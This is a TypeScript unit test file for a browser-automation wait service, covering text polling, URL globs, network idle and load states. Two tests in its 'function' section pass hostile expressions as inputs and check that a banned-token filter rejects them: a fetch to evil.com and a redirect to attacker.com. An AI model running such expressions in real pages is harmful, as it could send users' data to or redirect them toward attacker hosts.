/**
 * Unit tests for WaitService and NetworkIdleTracker.
 * - text poll
 * - url glob matching
 * - networkidle (with mock NetworkIdleTracker)
 * - banned-token rejection on 'function' target
 */

import { describe, it, expect, vi, beforeEach } from 'vitest';
import { WaitService } from '@main/wait/WaitService';
import { NetworkIdleTracker } from '@main/wait/NetworkIdleTracker';
import { RefStore } from '@main/refs/RefStore';
import { LocatorResolver } from '@main/refs/LocatorResolver';
import { EventEmitter } from 'node:events';

// ─── Helpers ──────────────────────────────────────────────────────────────────

function makeTextCdp(innerText: string) {
  return {
    send: vi.fn().mockImplementation((_method: string, params?: Record<string, unknown>) => {
      const expr = params?.expression as string | undefined;
      if (expr && expr.includes('innerText')) {
        return Promise.resolve({ result: { type: 'object', value: { found: innerText.length > 0 } } });
      }
      if (expr && expr.includes('location.href')) {
        return Promise.resolve({ result: { type: 'string', value: 'https://example.com/dashboard' } });
      }
      if (expr && expr.includes('readyState')) {
        return Promise.resolve({ result: { type: 'string', value: 'complete' } });
      }
      return Promise.resolve({ result: { type: 'string', value: innerText } });
    }),
    on: vi.fn(),
    off: vi.fn(),
  };
}

function makeRefStore() {
  return new RefStore();
}

function makeResolver(cdpSend?: ReturnType<typeof vi.fn>) {
  return new LocatorResolver(cdpSend);
}

// ─── NetworkIdleTracker unit tests ────────────────────────────────────────────

describe('NetworkIdleTracker', () => {
  it('emits idle after idleWindowMs when no requests inflight', async () => {
    const emitter = new EventEmitter();
    const tracker = new NetworkIdleTracker(
      emitter as unknown as import('@main/wait/NetworkIdleTracker').CDPNetworkClientLike,
      { idleThreshold: 0, idleWindowMs: 50 },
    );

    const result = await tracker.waitForIdle(500);
    tracker.dispose();

    expect(result.ok).toBe(true);
    expect(result.idleAt).toBeTruthy();
  });

  it('reports busy while requests are inflight and idle after they finish', async () => {
    const emitter = new EventEmitter();
    const tracker = new NetworkIdleTracker(
      emitter as unknown as import('@main/wait/NetworkIdleTracker').CDPNetworkClientLike,
      { idleThreshold: 0, idleWindowMs: 30 },
    );

    // Inject a request
    emitter.emit('Network.requestWillBeSent', { requestId: 'r1', type: 'fetch' });
    expect(tracker.inflightCount).toBe(1);

    // Finish it
    emitter.emit('Network.loadingFinished', { requestId: 'r1' });
    expect(tracker.inflightCount).toBe(0);

    const result = await tracker.waitForIdle(500);
    tracker.dispose();

    expect(result.ok).toBe(true);
  });

  it('times out when requests never finish', async () => {
    const emitter = new EventEmitter();
    const tracker = new NetworkIdleTracker(
      emitter as unknown as import('@main/wait/NetworkIdleTracker').CDPNetworkClientLike,
      { idleThreshold: 0, idleWindowMs: 50 },
    );

    // Inject request that never finishes
    emitter.emit('Network.requestWillBeSent', { requestId: 'r-stuck', type: 'fetch' });

    const result = await tracker.waitForIdle(100);
    tracker.dispose();

    expect(result.ok).toBe(false);
    expect(result.error).toBe('timeout');
  });

  it('ignores non-tracked resource types', () => {
    const emitter = new EventEmitter();
    const tracker = new NetworkIdleTracker(
      emitter as unknown as import('@main/wait/NetworkIdleTracker').CDPNetworkClientLike,
      { idleThreshold: 0, idleWindowMs: 50 },
    );

    emitter.emit('Network.requestWillBeSent', { requestId: 'r1', type: 'websocket' });
    expect(tracker.inflightCount).toBe(0);
    tracker.dispose();
  });
});

// ─── WaitService unit tests ───────────────────────────────────────────────────

describe('WaitService', () => {
  let refStore: RefStore;

  beforeEach(() => {
    refStore = makeRefStore();
  });

  // ── text poll ──────────────────────────────────────────────────────────────

  describe('target: text', () => {
    it('resolves ok when text is found in page body', async () => {
      const cdp = makeTextCdp('Welcome back');
      // Override to return found:true for text expression
      cdp.send.mockImplementation((_method: string, params?: Record<string, unknown>) => {
        const expr = params?.expression as string | undefined;
        if (expr?.includes('innerText')) {
          return Promise.resolve({ result: { type: 'object', value: { found: true } } });
        }
        return Promise.resolve({ result: { type: 'string', value: '' } });
      });

      const svc = new WaitService(cdp, () => undefined, refStore, makeResolver());
      const result = await svc.waitFor({
        target: { kind: 'text', text: 'Welcome back' },
        timeoutMs: 1000,
      });

      expect(result.ok).toBe(true);
      expect(result.elapsedMs).toBeGreaterThanOrEqual(0);
    });

    it('times out when text is never found', async () => {
      const cdp = makeTextCdp('');
      cdp.send.mockResolvedValue({
        result: { type: 'object', value: { found: false } },
      });

      const svc = new WaitService(cdp, () => undefined, refStore, makeResolver());
      const result = await svc.waitFor({
        target: { kind: 'text', text: 'Does not exist' },
        timeoutMs: 150,
        pollMs: 30,
      });

      expect(result.ok).toBe(false);
      expect(result.error).toBe('timeout');
    });

    it('returns error without CDP', async () => {
      const svc = new WaitService(undefined, () => undefined, refStore, makeResolver());
      const result = await svc.waitFor({
        target: { kind: 'text', text: 'hello' },
        timeoutMs: 100,
      });
      expect(result.ok).toBe(false);
      expect(result.error).toContain('CDP not available');
    });
  });

  // ── url glob ──────────────────────────────────────────────────────────────

  describe('target: url', () => {
    it('resolves ok when URL matches the glob', async () => {
      const cdp = {
        send: vi.fn().mockResolvedValue({
          result: { type: 'string', value: 'https://example.com/dashboard?tab=home' },
        }),
        on: vi.fn(),
        off: vi.fn(),
      };

      const svc = new WaitService(cdp, () => undefined, refStore, makeResolver());
      const result = await svc.waitFor({
        target: { kind: 'url', glob: 'https://example.com/dashboard*' },
        timeoutMs: 500,
      });

      expect(result.ok).toBe(true);
      expect(result.finalUrl).toBe('https://example.com/dashboard?tab=home');
    });

    it('times out when URL never matches', async () => {
      const cdp = {
        send: vi.fn().mockResolvedValue({
          result: { type: 'string', value: 'https://example.com/login' },
        }),
        on: vi.fn(),
        off: vi.fn(),
      };

      const svc = new WaitService(cdp, () => undefined, refStore, makeResolver());
      const result = await svc.waitFor({
        target: { kind: 'url', glob: 'https://example.com/dashboard*' },
        timeoutMs: 150,
        pollMs: 30,
      });

      expect(result.ok).toBe(false);
      expect(result.error).toBe('timeout');
    });

    it('supports single-char ? wildcard', async () => {
      const cdp = {
        send: vi.fn().mockResolvedValue({
          result: { type: 'string', value: 'https://example.com/page1' },
        }),
        on: vi.fn(),
        off: vi.fn(),
      };

      const svc = new WaitService(cdp, () => undefined, refStore, makeResolver());
      const result = await svc.waitFor({
        target: { kind: 'url', glob: 'https://example.com/page?' },
        timeoutMs: 500,
      });

      expect(result.ok).toBe(true);
    });
  });

  // ── networkidle ───────────────────────────────────────────────────────────

  describe('target: load networkidle', () => {
    it('resolves ok when NetworkIdleTracker reports idle', async () => {
      const emitter = new EventEmitter();
      const tracker = new NetworkIdleTracker(
        emitter as unknown as import('@main/wait/NetworkIdleTracker').CDPNetworkClientLike,
        { idleThreshold: 0, idleWindowMs: 30 },
      );

      const cdp = { send: vi.fn(), on: vi.fn(), off: vi.fn() };
      const svc = new WaitService(cdp, () => undefined, refStore, makeResolver(), tracker);

      const result = await svc.waitFor({
        target: { kind: 'load', state: 'networkidle' },
        timeoutMs: 500,
      });
      tracker.dispose();

      expect(result.ok).toBe(true);
    });

    it('returns error when NetworkIdleTracker times out', async () => {
      const emitter = new EventEmitter();
      const tracker = new NetworkIdleTracker(
        emitter as unknown as import('@main/wait/NetworkIdleTracker').CDPNetworkClientLike,
        { idleThreshold: 0, idleWindowMs: 200 },
      );

      // Keep a request inflight so it never goes idle
      emitter.emit('Network.requestWillBeSent', { requestId: 'stuck', type: 'fetch' });

      const cdp = { send: vi.fn(), on: vi.fn(), off: vi.fn() };
      const svc = new WaitService(cdp, () => undefined, refStore, makeResolver(), tracker);

      const result = await svc.waitFor({
        target: { kind: 'load', state: 'networkidle' },
        timeoutMs: 100,
      });
      tracker.dispose();

      expect(result.ok).toBe(false);
    });
  });

  // ── function — banned-token rejection ────────────────────────────────────

  describe('target: function', () => {
    it('rejects expression containing fetch(', async () => {
      const cdp = { send: vi.fn(), on: vi.fn(), off: vi.fn() };
      const svc = new WaitService(cdp, () => undefined, refStore, makeResolver());

      const result = await svc.waitFor({
        target: { kind: 'function', expression: 'fetch("https://evil.com").then(r=>r.text())' },
        timeoutMs: 500,
      });

      expect(result.ok).toBe(false);
      expect(result.error).toContain('banned token');
    });

    it('rejects expression containing location mutation', async () => {
      const cdp = { send: vi.fn(), on: vi.fn(), off: vi.fn() };
      const svc = new WaitService(cdp, () => undefined, refStore, makeResolver());

      const result = await svc.waitFor({
        target: { kind: 'function', expression: 'location.href = "https://attacker.com"' },
        timeoutMs: 500,
      });

      expect(result.ok).toBe(false);
      expect(result.error).toContain('banned token');
    });

    it('resolves ok when read-only expression returns truthy', async () => {
      const cdp = {
        send: vi.fn().mockResolvedValue({
          result: { type: 'boolean', value: true },
        }),
        on: vi.fn(),
        off: vi.fn(),
      };
      const svc = new WaitService(cdp, () => undefined, refStore, makeResolver());

      const result = await svc.waitFor({
        target: { kind: 'function', expression: 'document.title.length > 0', readonly: true },
        timeoutMs: 500,
      });

      expect(result.ok).toBe(true);
    });

    it('returns error when expression throws via exceptionDetails', async () => {
      const cdp = {
        send: vi.fn().mockResolvedValue({
          result: { type: 'undefined' },
          exceptionDetails: { text: 'ReferenceError: foo is not defined' },
        }),
        on: vi.fn(),
        off: vi.fn(),
      };
      const svc = new WaitService(cdp, () => undefined, refStore, makeResolver());

      const result = await svc.waitFor({
        target: { kind: 'function', expression: 'foo + bar', readonly: true },
        timeoutMs: 500,
      });

      expect(result.ok).toBe(false);
      expect(result.error).toContain('threw');
    });

    it('returns error without CDP', async () => {
      const svc = new WaitService(undefined, () => undefined, refStore, makeResolver());
      const result = await svc.waitFor({
        target: { kind: 'function', expression: 'true', readonly: true },
        timeoutMs: 100,
      });
      expect(result.ok).toBe(false);
      expect(result.error).toContain('CDP not available');
    });
  });

  // ── load: domcontentloaded / load ─────────────────────────────────────────

  describe('target: load (domcontentloaded / load)', () => {
    it('resolves when readyState is interactive for domcontentloaded', async () => {
      const cdp = {
        send: vi.fn().mockResolvedValue({
          result: { type: 'string', value: 'interactive' },
        }),
        on: vi.fn(),
        off: vi.fn(),
      };
      const svc = new WaitService(cdp, () => undefined, refStore, makeResolver());
      const result = await svc.waitFor({
        target: { kind: 'load', state: 'domcontentloaded' },
        timeoutMs: 500,
      });
      expect(result.ok).toBe(true);
    });

    it('resolves when readyState is complete for load', async () => {
      const cdp = {
        send: vi.fn().mockResolvedValue({
          result: { type: 'string', value: 'complete' },
        }),
        on: vi.fn(),
        off: vi.fn(),
      };
      const svc = new WaitService(cdp, () => undefined, refStore, makeResolver());
      const result = await svc.waitFor({
        target: { kind: 'load', state: 'load' },
        timeoutMs: 500,
      });
      expect(result.ok).toBe(true);
    });
  });
});
